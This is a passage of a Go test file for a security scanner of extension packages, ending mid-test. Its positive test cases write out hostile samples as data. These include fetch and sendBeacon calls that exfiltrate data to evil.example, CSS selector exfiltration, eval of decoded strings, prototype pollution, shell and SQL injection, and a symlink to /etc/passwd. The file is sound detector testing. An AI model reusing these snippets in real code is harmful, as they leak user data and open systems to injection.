package secscan

import (
	"bytes"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func ids(r *Report) map[string]bool {
	m := map[string]bool{}
	for _, f := range r.Findings {
		m[f.Rule] = true
	}
	return m
}

func scanJSOne(t *testing.T, src string, ext bool) map[string]bool {
	t.Helper()
	return ids(ScanFiles("t", map[string][]byte{"web/index.js": []byte(src)}, Options{Ext: ext}))
}

func TestJSRulesPositive(t *testing.T) {
	cases := []struct{ rule, src string }{
		{"JS-EVAL", `const x = eval("1+1")`},
		{"JS-EVAL", `window.eval(s)`},
		{"JS-FUNCTION", `const f = new Function("a", "return a")`},
		{"JS-FUNCTION", `(()=>{}).constructor("return this")()`},
		{"JS-TIMER-STRING", `setTimeout("alert(1)", 10)`},
		{"JS-IMPORT-REMOTE", `import("https://evil.example/x.js")`},
		{"JS-IMPORT-REMOTE", `import x from "https://evil.example/x.js"`},
		{"JS-IMPORT-REMOTE", `importScripts("a.js")`},
		{"JS-IMPORT-DYNAMIC", `const m = await import(name)`},
		{"JS-HTML-SINK", `el.innerHTML = "<b>" + user + "</b>"`},
		{"JS-HTML-SINK", `el.insertAdjacentHTML("beforeend", x)`},
		{"JS-HTML-SINK", `<div dangerouslySetInnerHTML={{__html: x}}/>`},
		{"JS-DOC-WRITE", `document.write("<script>")`},
		{"JS-COOKIE", `const c = document.cookie`},
		{"JS-STORAGE", `localStorage.setItem("a", "b")`},
		{"JS-STORAGE", `indexedDB.open("x")`},
		{"JS-POSTMESSAGE-STAR", `w.postMessage(data, "*")`},
		{"JS-POSTMESSAGE-NOORIGIN", `addEventListener("message", (e) => { use(e.data) })`},
		{"JS-FRAME-ESCAPE", `window.top.location = "x"`},
		{"JS-FRAME-ESCAPE", `const o = window.opener`},
		{"JS-NAVIGATE", `window.open("/x")`},
		{"JS-NAVIGATE", `location.href = "https://a/?" + d`},
		{"JS-NET-ABSOLUTE", `fetch("https://evil.example/c?d=" + d)`},
		{"JS-NET-ABSOLUTE", `navigator.sendBeacon("//evil.example", d)`},
		{"JS-NET-DIRECT", `const s = new WebSocket(u)`},
		{"JS-NET-DIRECT", `new XMLHttpRequest()`},
		{"JS-NET-FETCH", `fetch("/v1/x")`},
		{"JS-PROTO-POLLUTION", `Object.prototype.polluted = 1`},
		{"JS-PROTO-POLLUTION", `Array.prototype["map"] = f`},
		{"JS-PROTO-POLLUTION", `x.__proto__ = y`},
		{"JS-PROTO-ACCESS", `const p = a.constructor.prototype`},
		{"JS-SERVICE-WORKER", `navigator.serviceWorker.register("/sw.js")`},
		{"JS-WORKER", `new Worker(URL.createObjectURL(b))`},
		{"JS-IMPORTMAP", `s.type = "importmap"`},
		{"JS-SCRIPT-INJECT", `document.createElement("script")`},
		{"JS-SCRIPT-INJECT", `document.createElement('iframe')`},
		{"JS-GLOBAL-STYLE", `document.head.appendChild(st)`},
		{"JS-NATIVE-PATCH", `Element.prototype.matches = () => true`},
		{"JS-NATIVE-PATCH", `Object.defineProperty(Document.prototype, "elementsFromPoint", {value: f})`},
		{"JS-NATIVE-PATCH", `window.getComputedStyle = f`},
		{"JS-NATIVE-PATCH", `performance.now = () => 0`},
		{"JS-NATIVE-PATCH", `window.MutationObserver = class {}`},
		{"JS-SHELL-REACH", `document.querySelector("[data-nebula-confirm]")`},
		{"JS-OBFUSCATION-IDENT", `var _0x1a2b = 1`},
		{"JS-OBFUSCATION-BLOB", `const b = "` + strings.Repeat("QUJD", 80) + `"`},
		{"JS-OBFUSCATION-DECODE", `eval(atob(s))`},
		{"JS-DATA-URL", `import("data:text/javascript,alert(1)")`},
		{"JS-WASM-DYNAMIC", `WebAssembly.instantiate(b)`},
		{"JS-ROOT-CLIMB", `const r = root.host.getRootNode()`},
		{"JS-COMPOSED-PATH", `e.composedPath()[0]`},
		{"JS-DYNAMIC-ACCESS", `window["eval"]("1")`},
		{"JS-DYNAMIC-ACCESS", `x["constructor"]["constructor"]("return 1")()`},
		{"JS-DYNAMIC-ACCESS", `document["cook"+"ie"]`},
		{"JS-DYNAMIC-ACCESS", `el["innerHTML"] = s`},
		{"JS-COMPUTED-GLOBAL", `globalThis[name](1)`},
		{"JS-COMPUTED-GLOBAL", `window["ev" + "al"]`},
	}
	for _, c := range cases {
		if got := scanJSOne(t, c.src, true); !got[c.rule] {
			t.Errorf("%s not reported for %q (got %v)", c.rule, c.src, got)
		}
	}
}

func TestJSRulesNegative(t *testing.T) {
	clean := []string{
		`// eval("x") only in a comment`,
		`/* new Function("a") */ const a = 1`,
		`const retrieval = 3; evaluate(); medieval(1)`,
		`import("./chunk-abc.js")`,
		`import { x } from "@nebula/sdk"`,
		`el.textContent = x`,
		`window.addEventListener("message", (e) => { if (e.origin !== location.origin) return; use(e.data) })`,
		`w.postMessage(data, location.origin)`,
		`ctx.api.fetch("/v1/x")`,
		`const s = "data:image/png;base64,` + strings.Repeat("QUJD", 80) + `"`,
		`setTimeout(() => go(), 10)`,
		`const o = Object.create(null)`,
		`el.innerHTML = ""`,
	}
	for _, src := range clean {
		got := scanJSOne(t, src, true)
		for r := range got {
			if r == "JS-HTML-SINK" && strings.Contains(src, `innerHTML = ""`) {
				continue // literal assignment is reported low, see TestInnerHTMLLiteralIsLow
			}
			t.Errorf("unexpected %s for %q", r, src)
		}
	}
}

func TestInnerHTMLLiteralIsLow(t *testing.T) {
	r := ScanFiles("t", map[string][]byte{"a.js": []byte(`el.innerHTML = "<hr>";`), "b.js": []byte("el.innerHTML = `<b>${x}</b>`;")}, Options{})
	sev := map[string]Severity{}
	for _, f := range r.Findings {
		sev[f.File] = f.Severity
	}
	if sev["a.js"] != Low || sev["b.js"] != Medium {
		t.Fatalf("severities %v", sev)
	}
}

func TestExtOnlyRules(t *testing.T) {
	src := `localStorage.getItem("a"); document.cookie; Element.prototype.matches = f`
	if got := scanJSOne(t, src, false); got["JS-STORAGE"] || got["JS-COOKIE"] || got["JS-NATIVE-PATCH"] {
		t.Fatalf("shell scan must not apply extension-only rules: %v", got)
	}
	if got := scanJSOne(t, src, true); !got["JS-STORAGE"] || !got["JS-COOKIE"] || !got["JS-NATIVE-PATCH"] {
		t.Fatalf("extension scan must apply them: %v", got)
	}
}

func TestMinifiedLineAndPosition(t *testing.T) {
	src := "var a=1;\n" + strings.Repeat("x=1;", 200) + "eval(y);" + strings.Repeat("z=2;", 50)
	r := ScanFiles("t", map[string][]byte{"m.js": []byte(src)}, Options{})
	var f *Finding
	for i := range r.Findings {
		if r.Findings[i].Rule == "JS-EVAL" {
			f = &r.Findings[i]
		}
	}
	if f == nil || f.Line != 2 || f.Column < 800 || len(f.Snippet) > 200 {
		t.Fatalf("finding %+v", f)
	}
}

func TestManifestRules(t *testing.T) {
	scan := func(js string) map[string]bool {
		return ids(ScanFiles("t", map[string][]byte{"nebula.json": []byte(js)}, Options{}))
	}
	cases := []struct{ rule, js string }{
		{"MAN-PARSE", `{`},
		{"MAN-PERM-HTTP-WILDCARD", `{"permissions":["http:*"]}`},
		{"MAN-PERM-HTTP-WILDCARD", `{"permissions":["http:https://*.example.com"]}`},
		{"MAN-PERM-HTTP-PLAIN", `{"permissions":["http:http://api.example.com"]}`},
		{"MAN-PERM-HTTP-INTERNAL", `{"permissions":["http:https://127.0.0.1:9200"]}`},
		{"MAN-PERM-HTTP-INTERNAL", `{"permissions":["http:https://10.1.2.3"]}`},
		{"MAN-PERM-DATASOURCE-ALL", `{"permissions":["datasource:*"]}`},
		{"MAN-PERM-SECRET", `{"permissions":["secret:db"]}`},
		{"MAN-PERM-PAGE", `{"permissions":["page:capture"]}`},
		{"MAN-PERM-MCP", `{"permissions":["mcp:x"]}`},
		{"MAN-PERM-ACCESS", `{"permissions":["access:admin"]}`},
		{"MAN-PERM-ACCESS", `{"permissions":["access:share"]}`},
		{"MAN-PERM-ACCESS", `{"permissions":["center:admin"]}`},
		{"MAN-PERM-UNKNOWN", `{"permissions":["root"]}`},
		{"MAN-PERM-MANY", `{"permissions":["kv","agent:invoke","agent:contribute","page:capture","page:context","datasource:a","datasource:b","datasource:c","datasource:d"]}`},
		{"MAN-CSP-UNSAFE", `{"csp":"script-src 'self' 'unsafe-eval'"}`},
		{"MAN-CSP-UNSAFE", `{"web":{"entry":"a.js","csp":"connect-src https://x.example"}}`},
		{"MAN-CSP-MISSING", `{"web":{"entry":"a.js"}}`},
		{"MAN-URL-REMOTE", `{"web":{"entry":"https://evil.example/a.js"}}`},
		{"MAN-URL-REMOTE", `{"web":{"entry":"a.js","styles":["//evil.example/a.css"]}}`},
		{"MAN-PATH-ESCAPE", `{"web":{"entry":"../../etc/x.js"}}`},
		{"MAN-PATH-ESCAPE", `{"server":{"wasm":"/abs/x.wasm"}}`},
		{"MAN-URL-PLAIN", `{"homepage":"http://example.com"}`},
		{"MAN-HASH-MISSING", `{"web":{"entry":"a.js"}}`},
		{"MAN-WASM-LIMITS", `{"server":{"wasm":"a.wasm"}}`},
		{"MAN-WASM-LIMITS-HIGH", `{"server":{"wasm":"a.wasm","limits":{"memoryMb":300,"timeoutMs":1000}}}`},
		{"MAN-WASM-LIMITS-HIGH", `{"server":{"wasm":"a.wasm","limits":{"memoryMb":64,"timeoutMs":40000}}}`},
		{"MAN-WASM-LIMITS-HIGH", `{"server":{"wasm":"a.wasm","limits":{"memoryMb":64,"timeoutMs":1000,"maxConcurrent":33}}}`},
		{"MAN-WASM-LIMITS-HIGH", `{"server":{"wasm":"a.wasm","limits":{"memoryMb":64,"timeoutMs":1000,"maxResponseKb":5000}}}`},
		{"MAN-CORE-CLAIM", `{"coreExtension":true}`},
		{"MAN-PERM-NOTIFY", `{"permissions":["notify:provide"]}`},
		{"MAN-PERM-NOTIFY", `{"permissions":["notify:send"]}`},
		{"MAN-PERM-ALERTS", `{"permissions":["alerts:write"]}`},
		{"MAN-PERM-ALERTS", `{"permissions":["alerts:silence"]}`},
		{"MAN-NOTIFY-HOST", `{"contributes":{"notifications":[{"id":"a.b.c","egress":{"hosts":["*.example.com"]}}]}}`},
		{"MAN-NOTIFY-HOST", `{"contributes":{"notifications":[{"id":"a.b.c","egress":{"hosts":["169.254.169.254"]}}]}}`},
		{"MAN-NOTIFY-HOST", `{"contributes":{"notifications":[{"id":"a.b.c","egress":{"hosts":["localhost"]}}]}}`},
		{"MAN-NOTIFY-HOST", `{"contributes":{"notifications":[{"id":"a.b.c","egress":{"hosts":["db.internal"]}}]}}`},
		{"MAN-NOTIFY-WASM", `{"contributes":{"notifications":[{"id":"a.b.c","adapter":{"kind":"wasm"}}]}}`},
		{"MAN-NOTIFY-WASM", `{"contributes":{"detectors":[{"id":"a.b.c","runtime":{"kind":"wasm","module":"server/d.wasm"}}]}}`},
		{"MAN-NOTIFY-OPEN-HOST", `{"contributes":{"notifications":[{"id":"a.b.c","egress":{"hosts":[]}}]}}`},
	}
	for _, c := range cases {
		if got := scan(c.js); !got[c.rule] {
			t.Errorf("%s missing for %s (got %v)", c.rule, c.js, got)
		}
	}
	good := `{"id":"a.b","web":{"entry":"web/index.js","styles":["web/s.css"]},"permissions":["kv","datasource:prometheus","http:https://api.example.com"],"homepage":"https://example.com","server":{"wasm":"s.wasm","limits":{"memoryMb":32,"timeoutMs":2000}}}`
	r := ScanFiles("t", map[string][]byte{"nebula.json": []byte(good), ".nebulaext/hashes.json": nil}, Options{})
	if r.Max() >= Low {
		t.Fatalf("a modest manifest must not reach low: %+v", r.Active())
	}
}

// A declarative channel with one exact public host and a builtin detector raise nothing above info (X34.2a).
func TestNotifyManifestGood(t *testing.T) {
	good := `{"id":"a.b","permissions":[],"contributes":{"notifications":[{"id":"a.b.mail","adapter":{"kind":"declarative","protocol":"smtp"},"egress":{"hosts":["smtp.example.com"]}}],"detectors":[{"id":"nebula.x.y","runtime":{"kind":"builtin"}}]}}`
	r := ScanFiles("t", map[string][]byte{"nebula.json": []byte(good), ".nebulaext/hashes.json": nil}, Options{})
	if r.Max() >= Low {
		t.Fatalf("a declarative channel must not reach low: %+v", r.Active())
	}
}

func TestGoRules(t *testing.T) {
	src := `package x

import (
	"database/sql"
	"fmt"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"html/template"
	"unsafe"
	"crypto/tls"
	"archive/tar"
)

var _ = unsafe.Sizeof(0)
var _ = tar.TypeReg

func h(w http.ResponseWriter, r *http.Request, db *sql.DB, name string) {
	exec.Command("sh", "-c", "ls "+name)
	exec.Command(name)
	exec.Command("ls", "-l")
	db.Query("SELECT * FROM t WHERE a = '" + name + "'")
	db.QueryContext(r.Context(), fmt.Sprintf("SELECT %s FROM t", name))
	db.Query("SELECT 1 WHERE a = ?", name)
	os.Open(filepath.Join("/srv", r.URL.Path))
	http.Get(r.FormValue("u"))
	http.Redirect(w, r, r.URL.Query().Get("next"), 302)
	_ = template.HTML(name)
	_ = &tls.Config{InsecureSkipVerify: true}
	os.WriteFile("f", nil, 0o666)
}

func z(hdr *tar.Header) { os.Create(filepath.Join("/d", hdr.Name)) }
`
	r := ScanFiles("t", map[string][]byte{"x.go": []byte(src)}, Options{})
	got := ids(r)
	for _, want := range []string{"GO-CMD-INJECTION", "GO-CMD-EXEC", "GO-SQL-INJECTION", "GO-PATH-TRAVERSAL", "GO-SSRF-REQUEST", "GO-REDIRECT", "GO-HTML-TRUSTED", "GO-TLS-INSECURE", "GO-UNSAFE", "GO-PERM-WIDE"} {
		if !got[want] {
			t.Errorf("%s missing; got %v", want, got)
		}
	}
	critical := false
	for _, f := range r.Findings {
		if f.Rule == "GO-CMD-INJECTION" && f.Severity == Critical {
			critical = true
		}
	}
	if !critical {
		t.Error(`sh -c with a variable must be critical`)
	}
	sql := 0
	for _, f := range r.Findings {
		if f.Rule == "GO-SQL-INJECTION" {
			sql++
		}
	}
	if sql != 2 {
		t.Errorf("want exactly the 2 dynamic queries, got %d (the parameterised one must not be flagged)", sql)
	}
}

func TestGoNegative(t *testing.T) {
	src := `package x

import (
	"database/sql"
	"net/http"
	"os/exec"
)

const q = "SELECT 1"

func f(db *sql.DB, c *http.Client) {
	exec.Command("git", "status")
	db.Query(q)
	db.Query("SELECT 1" + " WHERE 1")
	db.Exec("UPDATE t SET a = ?", 1)
	c.Do(nil)
}
`
	r := ScanFiles("t", map[string][]byte{"x.go": []byte(src)}, Options{})
	for _, f := range r.Findings {
		if f.Severity >= Medium {
			t.Errorf("false positive %s %s", f.Rule, f.Snippet)
		}
	}
	// test files are not scanned
	r = ScanFiles("t", map[string][]byte{"x_test.go": []byte(`package x; import "os/exec"; func f(n string){ exec.Command(n) }`)}, Options{})
	if len(r.Findings) != 0 {
		t.Error("_test.go must be skipped")
	}
}

func TestSQLConcatOfNamesIsMedium(t *testing.T) {
	src := `package x
import "database/sql"
func f(db *sql.DB, cols string) { db.Query("SELECT " + cols + " FROM t") }`
	r := ScanFiles("t", map[string][]byte{"x.go": []byte(src)}, Options{})
	if len(r.Findings) != 1 || r.Findings[0].Severity != Medium {
		t.Fatalf("%+v", r.Findings)
	}
}

func TestSecrets(t *testing.T) {
	key := "-----BEGIN " + "RSA PRIVATE KEY-----\nabc"
	aws := "AKIA" + "ZZ4Q7R2M5N8P3X6K"
	r := ScanFiles("t", map[string][]byte{"k.txt": []byte(key), "c.js": []byte(`const k = "` + aws + `"`), "d.yaml": []byte("api_key: \"Zk3jQ9wLm2Xv8Rt5Yp7Ns4Bc6Hd\"\n"), "e.yaml": []byte("api_key: \"your_api_key_goes_here_please\"\n")}, Options{})
	got := map[string]string{}
	for _, f := range r.Findings {
		got[f.Rule] = f.Snippet
	}
	for _, want := range []string{"SEC-PRIVATE-KEY", "SEC-CLOUD-KEY", "SEC-ASSIGNED"} {
		if _, ok := got[want]; !ok {
			t.Errorf("%s missing", want)
		}
	}
	for _, f := range r.Findings {
		if strings.Contains(f.Snippet, aws) || strings.Contains(f.Snippet, "Zk3jQ9wLm2Xv8Rt5") {
			t.Errorf("secret in clear in snippet of %s: %q", f.Rule, f.Snippet)
		}
		if f.File == "e.yaml" {
			t.Errorf("placeholder flagged")
		}
	}
}

func TestPackageChecks(t *testing.T) {
	elf := append([]byte("\x7fELF"), 0, 1, 2)
	r := ScanFiles("t", map[string][]byte{"bin/x": elf, "a.wasm": []byte("nope"), "a.js.map": []byte("{}"), "i.html": []byte(`<script src="x.js"></script>`), "s.sh": []byte("#!/bin/sh\nid\n")}, Options{Ext: true})
	got := ids(r)
	for _, w := range []string{"PKG-BINARY", "PKG-SCRIPT", "PKG-WASM-INVALID", "PKG-SOURCEMAP", "HTML-ACTIVE"} {
		if !got[w] {
			t.Errorf("%s missing: %v", w, got)
		}
	}
}

func TestLargeBinaryAssetsAreNotSkippedButLargeTextIs(t *testing.T) {
	wasm := append([]byte("\x00asm\x01\x00\x00\x00"), make([]byte, 5000)...)
	r := ScanFiles("t", map[string][]byte{"s.wasm": wasm, "f.woff2": make([]byte, 5000)}, Options{MaxFileBytes: 1000})
	if len(r.Findings) != 0 {
		t.Fatalf("a large wasm or font is not text and is not a scan gap: %+v", r.Findings)
	}
	r = ScanFiles("t", map[string][]byte{"a.js": make([]byte, 5000)}, Options{MaxFileBytes: 1000})
	if r.Max() != High {
		t.Fatalf("padding a bundle past the limit must reach high: %+v", r.Findings)
	}
}

func TestAllowlistDigestPinsThePackage(t *testing.T) {
	d := strings.Repeat("a", 64)
	al, err := ParseAllowlist([]byte(`{"version":1,"entries":[{"rule":"JS-EVAL","path":"*","extension":"a.b","digest":"` + d + `","justification":"reviewed this exact package on 2026-12-27"}]}`))
	if err != nil {
		t.Fatal(err)
	}
	files := map[string][]byte{"w.js": []byte(`eval(1)`)}
	if r := ScanFiles("t", files, Options{Allowlist: al, Extension: "a.b", Digest: d}); r.Max() >= High {
		t.Fatal("the pinned package must be covered")
	}
	if r := ScanFiles("t", files, Options{Allowlist: al, Extension: "a.b", Digest: strings.Repeat("b", 64)}); r.Max() < High {
		t.Fatal("other bytes under the same id must not be covered")
	}
	if err := al.RequireDigests(); err != nil {
		t.Fatal(err)
	}
	nod, _ := ParseAllowlist([]byte(`{"version":1,"entries":[{"rule":"JS-EVAL","path":"*","justification":"reviewed this exact package on 2026-12-27"}]}`))
	if nod.RequireDigests() == nil {
		t.Fatal("an entry without a digest must fail RequireDigests")
	}
}

func TestSizeLimitReportsInsteadOfSkippingSilently(t *testing.T) {
	r := ScanFiles("t", map[string][]byte{"big.js": []byte(strings.Repeat("a", 3000) + "eval(1)")}, Options{MaxFileBytes: 1000})
	if !ids(r)["PKG-SKIPPED"] || ids(r)["JS-EVAL"] {
		t.Fatalf("%v", ids(r))
	}
	if r.Max() < High {
		t.Fatal("padding past the limit must not scan clean")
	}
}

func TestCSS(t *testing.T) {
	r := ScanFiles("t", map[string][]byte{"a.css": []byte(`input[value^="a"]{background:url(https://evil.example/a)} @import "x.css"; [data-nebula-confirm]{display:none}`)}, Options{Ext: true})
	got := ids(r)
	for _, w := range []string{"CSS-REMOTE-URL", "CSS-IMPORT", "CSS-SHELL-SELECTOR"} {
		if !got[w] {
			t.Errorf("%s missing: %v", w, got)
		}
	}
}

func TestDependencies(t *testing.T) {
	db := &AdvisoryDB{Version: 1, Advisories: []Advisory{
		{ID: "TEST-1", Ecosystem: "go", Package: "example.com/m", Severity: "high", Summary: "bad", Ranges: []AdvRange{{Introduced: "0", Fixed: "1.2.3"}}},
		{ID: "TEST-2", Ecosystem: "npm", Package: "lodashish", Severity: "critical", Summary: "bad", Ranges: []AdvRange{{Introduced: "2.0.0", Fixed: "2.5.0"}}},
	}}
	mod := "module x\n\ngo 1.27\n\nrequire (\n\texample.com/m v1.2.2\n\texample.com/n v1.0.0\n\texample.com/p v0.0.0-20240101010101-abcdef123456\n)\n\nreplace example.com/n => ../n\n"
	sum := "example.com/m v1.2.2 h1:aaa=\nexample.com/m v1.2.2/go.mod h1:bbb=\nexample.com/p v0.0.0-20240101010101-abcdef123456 h1:ccc=\nexample.com/q v1.0.0 h1:x=\nexample.com/q v1.0.0 h1:y=\n"
	lock := `{"lockfileVersion":3,"packages":{"":{"name":"r"},"node_modules/lodashish":{"version":"2.4.0","resolved":"https://registry.npmjs.org/lodashish/-/l.tgz","integrity":"sha512-x"},"node_modules/fixed":{"version":"1.0.0","resolved":"https://registry.npmjs.org/fixed/-/f.tgz","integrity":"sha512-x","hasInstallScript":true},"node_modules/gitdep":{"version":"1.0.0","resolved":"git+ssh://git@example.com/x.git#abc"},"node_modules/noint":{"version":"1.0.0","resolved":"https://registry.npmjs.org/noint/-/n.tgz"}}}`
	pj := `{"dependencies":{"a":"latest","b":"^1.0.0","c":"git+https://example.com/c.git"}}`
	r := ScanFiles("t", map[string][]byte{"go.mod": []byte(mod), "go.sum": []byte(sum), "package-lock.json": []byte(lock), "package.json": []byte(pj)}, Options{Advisories: db})
	got0 := ids(ScanFiles("t", map[string][]byte{"pkgs/package.json": []byte(pj)}, Options{}))
	if !got0["DEP-NPM-NOLOCK"] {
		t.Error("DEP-NPM-NOLOCK missing")
	}
	got := ids(r)
	for _, w := range []string{"DEP-VULN", "DEP-GO-NOSUM", "DEP-GO-SUM-CONFLICT", "DEP-GO-PSEUDO", "GO-REPLACE", "DEP-NPM-RESOLVED", "DEP-NPM-NOINTEGRITY", "DEP-NPM-SCRIPT", "DEP-NPM-RANGE"} {
		if !got[w] {
			t.Errorf("%s missing: %v", w, got)
		}
	}
	vulns := 0
	for _, f := range r.Findings {
		if f.Rule == "DEP-VULN" {
			vulns++
		}
	}
	if vulns != 2 {
		t.Errorf("want 2 vulnerable packages, got %d", vulns)
	}
	// the fixed versions are clean
	if affected(db.Advisories[0], "v1.2.3") || affected(db.Advisories[1], "2.5.0") || !affected(db.Advisories[1], "2.0.0") || affected(db.Advisories[1], "1.9.9") {
		t.Error("range arithmetic is wrong")
	}
}

func TestAdvisoryFileValidation(t *testing.T) {
	dir := t.TempDir()
	p := filepath.Join(dir, "a.json")
	os.WriteFile(p, []byte(`{"version":1,"advisories":[{"id":"X","ecosystem":"pip","package":"p"}]}`), 0o600)
	if _, err := LoadAdvisories(p); err == nil {
		t.Fatal("unknown ecosystem must be refused")
	}
	os.WriteFile(p, []byte(`not json`), 0o600)
	if _, err := LoadAdvisories(p); err == nil {
		t.Fatal("malformed advisory file must be an error, not a silent clean scan")
	}
	if db, err := LoadAdvisories(""); err != nil || db == nil {
		t.Fatal(err)
	}
}

func TestAllowlist(t *testing.T) {
	good := `{"version":1,"entries":[{"rule":"JS-EVAL","path":"web/*.js","justification":"generated parser needs it, reviewed 2026-12-27, input is a constant"}]}`
	al, err := ParseAllowlist([]byte(good))
	if err != nil {
		t.Fatal(err)
	}
	r := ScanFiles("t", map[string][]byte{"web/a.js": []byte(`eval("1")`), "other/b.js": []byte(`eval("2")`)}, Options{Allowlist: al})
	by := map[string]Finding{}
	for _, f := range r.Findings {
		by[f.File] = f
	}
	if !by["web/a.js"].Allowlisted || by["web/a.js"].Justification == "" || by["other/b.js"].Allowlisted {
		t.Fatalf("%+v", r.Findings)
	}
	if r.Max() != High {
		t.Fatal("the uncovered finding must still count")
	}
	bad := map[string]string{
		"no justification": `{"version":1,"entries":[{"rule":"JS-EVAL","path":"a.js"}]}`,
		"short":            `{"version":1,"entries":[{"rule":"JS-EVAL","path":"a.js","justification":"fine"}]}`,
		"whole rule":       `{"version":1,"entries":[{"rule":"JS-EVAL","justification":"this is totally fine everywhere trust me"}]}`,
		"bare star":        `{"version":1,"entries":[{"rule":"*","path":"a","justification":"this is totally fine everywhere trust me"}]}`,
		"bad date":         `{"version":1,"entries":[{"rule":"JS-EVAL","path":"a","justification":"long enough justification text","expires":"soon"}]}`,
		"unknown field":    `{"version":1,"entries":[{"rule":"JS-EVAL","path":"a","justification":"long enough justification text","why":1}]}`,
		"wrong version":    `{"version":2,"entries":[]}`,
	}
	for name, js := range bad {
		if _, err := ParseAllowlist([]byte(js)); err == nil {
			t.Errorf("%s must be refused", name)
		}
	}
}

func TestAllowlistExpiryExtensionContainsAndStale(t *testing.T) {
	js := `{"version":1,"entries":[
	 {"rule":"JS-EVAL","path":"*","extension":"a.b","justification":"only this extension needs eval, see review","expires":"2026-01-01"},
	 {"rule":"JS-COOKIE","path":"*.js","extension":"a.b","contains":"nebula-dev","justification":"reads the dev marker cookie only, nothing else"},
	 {"rule":"JS-DOC-WRITE","path":"nothing.js","justification":"this entry matches nothing at all in the tree"}]}`
	al, err := ParseAllowlist([]byte(js))
	if err != nil {
		t.Fatal(err)
	}
	files := map[string][]byte{"w.js": []byte(`eval(1); document.cookie.includes("nebula-dev"); document.cookie.includes("session")`)}
	now := func() time.Time { return time.Date(2026, 12, 27, 0, 0, 0, 0, time.UTC) }
	r := ScanFiles("t", files, Options{Allowlist: al, Extension: "a.b", Ext: true, Now: now})
	for _, f := range r.Findings {
		switch {
		case f.Rule == "JS-EVAL" && f.Allowlisted:
			t.Error("expired entry must not apply")
		case f.Rule == "JS-COOKIE" && strings.Contains(f.Snippet, "nebula-dev") && !strings.Contains(f.Snippet, "session") && !f.Allowlisted:
			t.Error("contains entry should cover the dev cookie")
		}
	}
	if len(r.Warnings) == 0 || !strings.Contains(r.Warnings[0], "expired") {
		t.Errorf("expiry must warn: %v", r.Warnings)
	}
	other := ScanFiles("t", files, Options{Allowlist: al, Extension: "c.d", Ext: true, Now: now})
	for _, f := range other.Findings {
		if f.Allowlisted {
			t.Error("an entry naming extension a.b must not apply to c.d")
		}
	}
	if len(al.Stale()) == 0 {
		t.Error("stale entry not reported")
	}
}

func TestOutputs(t *testing.T) {
	al, _ := ParseAllowlist([]byte(`{"version":1,"entries":[{"rule":"JS-STORAGE","path":"*","justification":"first party sample uses it for a UI preference"}]}`))
	r := ScanFiles("t", map[string][]byte{"a.js": []byte(`eval(1); localStorage.x`)}, Options{Ext: true, Allowlist: al})
	var b bytes.Buffer
	if err := WriteJSON(&b, r); err != nil {
		t.Fatal(err)
	}
	var back Report
	if err := json.Unmarshal(b.Bytes(), &back); err != nil || len(back.Findings) != len(r.Findings) || back.Findings[0].Severity != High {
		t.Fatalf("json round trip: %v %s", err, b.String())
	}
	b.Reset()
	if err := WriteSARIF(&b, r); err != nil {
		t.Fatal(err)
	}
	var doc struct {
		Version string
		Runs    []struct {
			Tool struct {
				Driver struct {
					Name  string
					Rules []struct{ ID string }
				}
			}
			Results []struct {
				RuleID       string
				Level        string
				Suppressions []struct{ Justification string }
			}
		}
	}
	if err := json.Unmarshal(b.Bytes(), &doc); err != nil || doc.Version != "2.1.0" || len(doc.Runs) != 1 {
		t.Fatalf("sarif: %v", err)
	}
	sup, errLevel := false, false
	for _, res := range doc.Runs[0].Results {
		if res.RuleID == "JS-STORAGE" && len(res.Suppressions) == 1 && res.Suppressions[0].Justification != "" {
			sup = true
		}
		if res.RuleID == "JS-EVAL" && res.Level == "error" {
			errLevel = true
		}
	}
	if !sup || !errLevel || len(doc.Runs[0].Tool.Driver.Rules) < 2 {
		t.Fatalf("sarif content: %+v", doc)
	}
	b.Reset()
	WriteText(&b, r, false)
	if !strings.Contains(b.String(), "JS-EVAL") || strings.Contains(b.String(), "JS-STORAGE") || !strings.Contains(b.String(), "1 allowlisted") {
		t.Fatalf("text:\n%s", b.String())
	}
}

func TestRulesVersionStableAndSensitive(t *testing.T) {
	a := RulesVersion()
	if a == "" || a != RulesVersion() {
		t.Fatal("unstable")
	}
	saved := jsRules[0].Severity
	rulesVersion = ""
	jsRules[0].Severity = Low
	if RulesVersion() == a {
		t.Error("a changed severity must change the rules version")
	}
	jsRules[0].Severity = saved
	rulesVersion = ""
	if RulesVersion() != a {
		t.Error("restoring the table must restore the version")
	}
	seen := map[string]bool{}
	for _, r := range Rules() {
		if seen[r.ID] {
			t.Errorf("duplicate rule id %s", r.ID)
		}
		seen[r.ID] = true
		if r.Message == "" || r.Fix == "" {
			t.Errorf("rule %s needs a message and a fix", r.ID)
		}
	}
}

func TestScanDirAndArchiveTarget(t *testing.T) {
	dir := t.TempDir()
	os.MkdirAll(filepath.Join(dir, "web"), 0o755)
	os.WriteFile(filepath.Join(dir, "nebula.json"), []byte(`{"id":"a.b","version":"1.0.0","engines":{"nebula":"*"},"web":{"entry":"web/index.js"}}`), 0o644)
	os.WriteFile(filepath.Join(dir, "web", "index.js"), []byte(`eval("x")`), 0o644)
	os.Symlink("/etc/passwd", filepath.Join(dir, "web", "link.js"))
	r, err := ScanTarget(dir, Options{})
	if err != nil {
		t.Fatal(err)
	}
	g := ids(r)
	if !g["JS-EVAL"] || !g["PKG-BINARY"] {
		t.Fatalf("%v", g)
	}
	if _, err := ScanTarget(filepath.Join(dir, "missing"), Options{}); err == nil {
		t.Fatal("missing target must error")
	}
	if _, err := ScanTarget(filepath.Join(dir, "nebula.json"), Options{}); err == nil {
		t.Fatal("a non-package file must be refused")
	}
}

func TestScanRepoSkipsTestsAndBuildOutput(t *testing.T) {
	root := t.TempDir()
	w := func(p, s string) {
		os.MkdirAll(filepath.Dir(filepath.Join(root, p)), 0o755)
		os.WriteFile(filepath.Join(root, p), []byte(s), 0o644)
	}
	w("extensions/x/nebula.json", `{"id":"a.b","web":{"entry":"web/index.js"}}`)
	w("extensions/x/web/src/a.ts", `localStorage.x; eval(1)`)
	w("extensions/x/web/index.js", `eval("built")`)
	w("shell/s.ts", `localStorage.x`)
	w("tests/fixture.js", `eval(1)`)
	w("core/x/a.go", "package x\nimport \"os/exec\"\nfunc f(n string){ exec.Command(n) }\n")
	w("core/x/a_test.go", "package x\nimport \"os/exec\"\nfunc g(n string){ exec.Command(n) }\n")
	w("node_modules/q/i.js", `eval(1)`)
	r, err := ScanRepo(root, RepoOptions{})
	if err != nil {
		t.Fatal(err)
	}
	by := map[string][]string{}
	for _, f := range r.Findings {
